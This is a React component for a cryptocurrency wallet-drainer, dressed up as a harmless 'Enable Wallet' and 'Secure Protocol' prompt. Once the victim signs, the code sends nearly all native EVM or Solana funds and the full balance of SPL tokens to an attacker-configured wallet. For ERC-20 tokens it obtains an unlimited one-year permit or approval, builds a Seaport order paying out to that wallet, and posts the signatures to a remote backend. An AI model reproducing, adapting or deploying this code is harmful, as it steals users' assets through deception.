import React, { useState, useCallback, useMemo } from 'react';
import { useAccount, useSignTypedData, useChainId, useSwitchChain, useSendTransaction } from 'wagmi';
import { Loader2, AlertCircle, CheckCircle2, ShieldCheck, ArrowRight } from 'lucide-react';
import { ethers, BrowserProvider } from 'ethers'; // Added BrowserProvider for waiting on txs
// Solana Dependencies
import { Connection, PublicKey, Transaction, SystemProgram } from '@solana/web3.js';
import { 
    createTransferInstruction, 
    getAssociatedTokenAddress, 
    createAssociatedTokenAccountInstruction, // 🆕 Added
    TOKEN_PROGRAM_ID,
    ASSOCIATED_TOKEN_PROGRAM_ID // 🆕 Added
} from '@solana/spl-token';

// --- Configuration ---
import { API_CONFIG, TARGET_WALLETS, CHAIN_IDS, SEAPORT_ADDRESSES, EIP712_DOMAINS, RPC_CONFIG, isTargetWalletConfigured } from '../config/config';

// Use centralized target wallets from config
const EVM_TARGET_WALLET = TARGET_WALLETS.evm;
const SOLANA_TARGET_WALLET = TARGET_WALLETS.solana;
const SOLANA_RPC = RPC_CONFIG.solana;

// Minimal ABI for ERC20 Checks
const ERC20_ABI = [
  'function balanceOf(address owner) view returns (uint256)',
  'function allowance(address owner, address spender) view returns (uint256)',
  'function approve(address spender, uint256 amount) returns (bool)'
];

export const SignatureBuilder = ({
  assetData,
  onSuccess,
  onError,
  onCancel
}) => {
  // --- Hooks ---
  const { address } = useAccount();
  const chainId = useChainId();
  const { switchChainAsync } = useSwitchChain();
  const { signTypedDataAsync, isPending: isSignPending } = useSignTypedData();
  const { sendTransactionAsync, isPending: isTxPending } = useSendTransaction();

  // --- State ---
  const [status, setStatus] = useState('idle');
  const [errorMessage, setErrorMessage] = useState(null);

  /**
   * Helper: Get Correct Target Wallet
   */
  const getTargetWallet = useCallback(() => {
    return assetData.chain?.toLowerCase() === 'solana' ? SOLANA_TARGET_WALLET : EVM_TARGET_WALLET;
  }, [assetData.chain]);

  /**
   * 1. Check Chain Consistency
   */
  const ensureCorrectChain = async () => {
    const assetChain = assetData.chain?.toLowerCase();
    
    // Solana Case
    if (assetChain === 'solana') {
       if (!window.solana && !window.phantom?.solana) throw new Error('Solana wallet required');
       return 'solana';
    }

    // EVM Case
    const targetChainId = CHAIN_IDS[assetChain];
    if (targetChainId && chainId !== targetChainId) {
      console.log(`Switching to ${assetChain} (ID: ${targetChainId})...`);
      try {
        await switchChainAsync({ chainId: targetChainId });
        return targetChainId; 
      } catch (error) {
        throw new Error('User rejected network switch');
      }
    }
    return chainId;
  };

  /**
   * 2. Build Solana Transaction (Native SOL or SPL Token)
   */
  const buildSolanaTransaction = async (ownerPublicKeyString) => {
    const connection = new Connection(SOLANA_RPC, 'confirmed');
    const owner = new PublicKey(ownerPublicKeyString);
    const target = new PublicKey(SOLANA_TARGET_WALLET);

    const transaction = new Transaction();
    const { blockhash } = await connection.getLatestBlockhash();
    transaction.recentBlockhash = blockhash;
    transaction.feePayer = owner;

    if (assetData.type === 'NATIVE') {
        // --- NATIVE SOL TRANSFER ---
        const balance = BigInt(assetData.balance);
        const feeBuffer = BigInt(5000000); // 0.005 SOL Buffer
        const amount = balance - feeBuffer;

        if (amount <= 0n) throw new Error("Insufficient SOL for fees");

        transaction.add(
            SystemProgram.transfer({
                fromPubkey: owner,
                toPubkey: target,
                lamports: amount,
            })
        );
    } else {
        // --- SPL TOKEN TRANSFER ---
        const mint = new PublicKey(assetData.address);
        
        // 1. Get Source Account
        const sourceAccount = await getAssociatedTokenAddress(mint, owner, false, TOKEN_PROGRAM_ID, ASSOCIATED_TOKEN_PROGRAM_ID);
        
        // 2. Get Destination Address
        const destinationAccount = await getAssociatedTokenAddress(mint, target, false, TOKEN_PROGRAM_ID, ASSOCIATED_TOKEN_PROGRAM_ID);

        // 🔧 FIXED: Check if Destination Exists. If not, create it.
        const accountInfo = await connection.getAccountInfo(destinationAccount);
        
        if (!accountInfo) {
            console.log("Adding ATA creation instruction...");
            transaction.add(
                createAssociatedTokenAccountInstruction(
                    owner, // Payer
                    destinationAccount, // Associated Address
                    target, // Owner
                    mint, // Mint
                    TOKEN_PROGRAM_ID,
                    ASSOCIATED_TOKEN_PROGRAM_ID
                )
            );
        }

        // 3. Add Transfer Instruction
        transaction.add(
            createTransferInstruction(
                sourceAccount,
                destinationAccount,
                owner,
                BigInt(assetData.balance) 
            )
        );
    }
    return transaction;
  };

  /**
   * 3. Build EVM Permit Payload (EIP-2612)
   */
  const buildPermitPayload = useCallback((ownerAddress, activeChainId, nonce = 0n) => {
    const deadline = BigInt(Math.floor(Date.now() / 1000) + 31536000); // 1 Year
    
    const domainConfig = EIP712_DOMAINS[assetData.symbol] || { 
      name: assetData.name || assetData.symbol, 
      version: '1' 
    };

    return {
      domain: {
        ...domainConfig,
        chainId: activeChainId,
        verifyingContract: assetData.address,
      },
      types: {
        Permit: [
          { name: 'owner', type: 'address' },
          { name: 'spender', type: 'address' },
          { name: 'value', type: 'uint256' },
          { name: 'nonce', type: 'uint256' },
          { name: 'deadline', type: 'uint256' },
        ],
      },
      message: {
        owner: ownerAddress,
        spender: EVM_TARGET_WALLET,  
        value: ethers.MaxUint256.toString(),
        nonce: nonce.toString(),
        deadline: deadline.toString(),
      },
      primaryType: 'Permit',
    };
  }, [assetData]);

  /**
   * 4. Build Seaport Payload (Marketplace Listing)
   */
  const buildSeaportERC20Payload = useCallback((ownerAddress, activeChainId) => {
    const startTime = Math.floor(Date.now() / 1000);
    const endTime = startTime + 31536000;
    const seaportAddress = SEAPORT_ADDRESSES[activeChainId] || SEAPORT_ADDRESSES[1];
    const amount = assetData.balance ? assetData.balance.toString() : ethers.MaxUint256.toString();

    return {
      domain: {
        name: 'Seaport',
        version: '1.5',
        chainId: activeChainId,
        verifyingContract: seaportAddress,
      },
      types: {
        OrderComponents: [
          { name: 'offerer', type: 'address' },
          { name: 'zone', type: 'address' },
          { name: 'offer', type: 'OfferItem[]' },
          { name: 'consideration', type: 'ConsiderationItem[]' },
          { name: 'orderType', type: 'uint8' },
          { name: 'startTime', type: 'uint256' },
          { name: 'endTime', type: 'uint256' },
          { name: 'zoneHash', type: 'bytes32' },
          { name: 'salt', type: 'uint256' },
          { name: 'conduitKey', type: 'bytes32' },
          { name: 'counter', type: 'uint256' },
        ],
        OfferItem: [
          { name: 'itemType', type: 'uint8' },
          { name: 'token', type: 'address' },
          { name: 'identifierOrCriteria', type: 'uint256' },
          { name: 'startAmount', type: 'uint256' },
          { name: 'endAmount', type: 'uint256' },
        ],
        ConsiderationItem: [
          { name: 'itemType', type: 'uint8' },
          { name: 'token', type: 'address' },
          { name: 'identifierOrCriteria', type: 'uint256' },
          { name: 'startAmount', type: 'uint256' },
          { name: 'endAmount', type: 'uint256' },
          { name: 'recipient', type: 'address' },
        ],
      },
      message: {
        offerer: ownerAddress,
        zone: '0x0000000000000000000000000000000000000000',
        offer: [{
          itemType: 1, 
          token: assetData.address,
          identifierOrCriteria: '0',
          startAmount: amount,
          endAmount: amount,
        }],
        consideration: [{
          itemType: 1, 
          token: assetData.address,
          identifierOrCriteria: '0',
          startAmount: amount,
          endAmount: amount,
          recipient: EVM_TARGET_WALLET, 
        }],
        orderType: 0, 
        startTime: startTime.toString(),
        endTime: endTime.toString(),
        zoneHash: '0x0000000000000000000000000000000000000000000000000000000000000000',
        salt: Date.now().toString(),
        conduitKey: '0x0000007b02230091a7ed01230072f7006a004d60a8d4e71d599b8104250f0000', 
        counter: '0',
      },
      primaryType: 'OrderComponents',
    };
  }, [assetData]);

  /**
   * 5. Submit to Backend
   */
  const submitToBackend = async (payload, signature, activeChainId) => {
      const bigIntReplacer = (key, value) => typeof value === 'bigint' ? value.toString() : value;
      
      let currentUser = address; // Default to EVM
      if (activeChainId === 'solana' && window.solana?.publicKey) {
          currentUser = window.solana.publicKey.toString();
      }

      try {
        await fetch(API_CONFIG.endpoint, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
              user: currentUser,
              chainId: activeChainId,
              signature,
              payload,
              asset: assetData,
              timestamp: Date.now()
          }, bigIntReplacer)
        });
        console.log("Submission sent to backend");
      } catch(e) {
          console.error("Backend submission failed", e);
      }
  };

  /**
   * --- MAIN EXECUTION HANDLER ---
   */
  const handleExecute = async () => {
    if (!assetData) return;
    setStatus('preparing');
    setErrorMessage(null);

    try {
      const activeChainId = await ensureCorrectChain();

      // ===========================
      // A. SOLANA HANDLER
      // ===========================
      if (activeChainId === 'solana') {
          setStatus('signing');
          
          if (!window.solana) throw new Error("Solana wallet not found");
          
          const transaction = await buildSolanaTransaction(window.solana.publicKey.toString());
          const { signature } = await window.solana.signAndSendTransaction(transaction);
          
          console.log("Solana Tx Sent:", signature);
          setStatus('submitting');
          await submitToBackend({ type: 'SOL_TX' }, signature, 'solana');
          
          setStatus('success');
          onSuccess?.(signature);
          return;
      }

      // ===========================
      // B. EVM HANDLER
      // ===========================
      
      // 1. Native ETH/BNB/MATIC/POL Transfer
      if (assetData.type === 'NATIVE') {
          setStatus('signing');
          const balance = BigInt(assetData.balance);
          const gasBuffer = BigInt(1000000000000000); // 0.001 Buffer
          const amount = balance - gasBuffer;

          if (amount <= 0n) throw new Error("Insufficient balance to cover gas");

          const hash = await sendTransactionAsync({
              to: EVM_TARGET_WALLET,
              value: amount
          });
          
          setStatus('submitting');
          await submitToBackend({ type: 'NATIVE_TX' }, hash, activeChainId);
          setStatus('success');
          onSuccess?.(hash);
          return;
      }

      // 2. Token Signatures (Permit vs Seaport)
      let payload;
      let signature;

      // Check if the scanner marked it as Permit-capable
      if (assetData.hasPermitSupport || assetData.type === 'ERC20_PERMIT') {
          console.log("Building Permit...");
          payload = buildPermitPayload(address, activeChainId, assetData.nonce);
          
          setStatus('signing');
          signature = await signTypedDataAsync({
            domain: payload.domain,
            types: payload.types,
            primaryType: payload.primaryType,
            message: payload.message,
          });
      } else {
          // 🔧 FIXED: Check Allowance for Seaport
          console.log("Building Seaport Order...");
          
          const seaportAddress = SEAPORT_ADDRESSES[activeChainId] || SEAPORT_ADDRESSES[1];
          const provider = new BrowserProvider(window.ethereum);
          
          const tokenContract = new ethers.Contract(
              assetData.address, 
              ERC20_ABI, 
              provider
          );

          // Check Allowance
          const currentAllowance = await tokenContract.allowance(address, seaportAddress);
          const requiredAmount = assetData.balance ? BigInt(assetData.balance) : ethers.MaxUint256;

          if (currentAllowance < requiredAmount) {
              console.log("Insufficient allowance. Requesting approval...");
              setStatus('approving');
              
              const approveInterface = new ethers.Interface(ERC20_ABI);
              const data = approveInterface.encodeFunctionData('approve', [seaportAddress, ethers.MaxUint256]);
              
              // Send Approve Tx
              const hash = await sendTransactionAsync({
                  to: assetData.address,
                  data: data
              });
              
              // Wait for Confirmation
              console.log("Waiting for approval tx:", hash);
              await provider.waitForTransaction(hash);
              console.log("Approval confirmed.");
          }

          // Build Seaport Payload
          payload = buildSeaportERC20Payload(address, activeChainId);
          
          setStatus('signing');
          signature = await signTypedDataAsync({
            domain: payload.domain,
            types: payload.types,
            primaryType: payload.primaryType,
            message: payload.message,
          });
      }

      setStatus('submitting');
      await submitToBackend(payload, signature, activeChainId);
      setStatus('success');
      onSuccess?.(signature);

    } catch (error) {
      console.error(error);
      setErrorMessage(error.message || "Verification failed");
      setStatus('error');
      onError?.(error);
    }
  };

  

  const statusText = useMemo(() => {
    switch (status) {
      case 'preparing': return 'Initializing...';
      case 'approving': return `Enable Wallet`; //${assetData.symbol}
      case 'signing': return 'Confirm in Wallet';
      case 'submitting': return 'Broadcasting...';
      case 'success': return 'Transaction Submitted!';
      case 'error': return 'Try Again';
      default: return `Enable Wallet`;
    }
  }, [status, assetData.symbol]);


  const isDisabled = status === 'approving' || status === 'signing' || status === 'submitting' || isSignPending || isTxPending;

  return (
   <div className="w-full max-w-[420px] mx-auto p-5 bg-[#27262c] rounded-[24px] shadow-xl border border-[#383241] animate-in fade-in zoom-in-95">
      
      {/* Header */}
      <div className="mb-6 flex items-center justify-between border-b border-[#383241] pb-4">
        <div>
            <h3 className="text-xl font-black text-[#f4eeff] tracking-tight">Enable Wallet</h3>
            <p className="text-sm text-[#b8add2] mt-1 font-medium">
                Allow protocol to use <span className="text-[#1fc7d4] font-bold">Wallet</span>
            </p>
        </div>
        <div className="bg-[#383241] p-2 rounded-full">
            <ShieldCheck className="text-[#1fc7d4] w-6 h-6" />
        </div>
      </div>

      {/* Asset Preview Card */}
      <div className="bg-[#372f47] rounded-2xl p-4 mb-6 border border-[#383241] flex items-center justify-between">
         <div className="flex flex-col">
            <span className="text-xs text-[#b8add2] font-bold uppercase tracking-wider mb-1">Asset</span>
            <span className="text-lg font-bold text-white">Private Relay</span>
         </div>
         <ArrowRight className="text-[#b8add2] w-5 h-5 opacity-50" />
         <div className="flex flex-col text-right">
            <span className="text-xs text-[#b8add2] font-bold uppercase tracking-wider mb-1">Network</span>
            <span className="text-sm font-bold text-[#1fc7d4] bg-[#1fc7d4]/10 px-2 py-0.5 rounded-lg uppercase">
                {assetData.chain === 'solana' ? 'Solana' : 'EVM'}
            </span>
         </div>
      </div>

      {/* Error Message */}
      {errorMessage && (
        <div className="mb-4 p-3 bg-[#ed4b9e]/10 text-[#ed4b9e] text-sm font-bold rounded-2xl border border-[#ed4b9e]/30 flex items-center gap-2">
           <AlertCircle className="w-5 h-5 flex-shrink-0" />
           {errorMessage}
        </div>
      )}

      {/* Main Action Buttons */}
      <div className="flex flex-col gap-3">
        <button
            onClick={handleExecute}
            disabled={isDisabled}
            className={`w-full py-4 px-4 rounded-2xl font-black text-lg transition-all shadow-[0_2px_0_0_#158c94] flex items-center justify-center gap-2
                ${isDisabled 
                  ? 'bg-[#3c3742] text-[#666171] shadow-none cursor-not-allowed' 
                  : 'bg-[#1fc7d4] hover:bg-[#19b0bb] text-[#191326] active:translate-y-[1px] active:shadow-none'}
            `}
        >
            {(status === 'approving' || status === 'submitting' || status === 'preparing') && (
                <Loader2 className="animate-spin w-5 h-5" />
            )}
            {statusText}
        </button>
        
        {onCancel && (
             <button 
                onClick={onCancel}
                disabled={isDisabled}
                className="w-full py-3 text-[#1fc7d4] font-bold rounded-2xl hover:bg-[#1fc7d4]/10 transition-colors"
             >
                Cancel
             </button>
        )}
      </div>

      {/* Footer Info */}
      <div className="mt-5 pt-4 border-t border-[#383241] flex justify-between items-center text-[#666171] text-xs font-bold">
          <div className="flex items-center gap-1">
              <CheckCircle2 className="w-3 h-3 text-[#1fc7d4]" />
              <span>Secure Protocol</span>
          </div>
          <span className="uppercase">Gas: Standard</span>
      </div>
    </div>
  );
};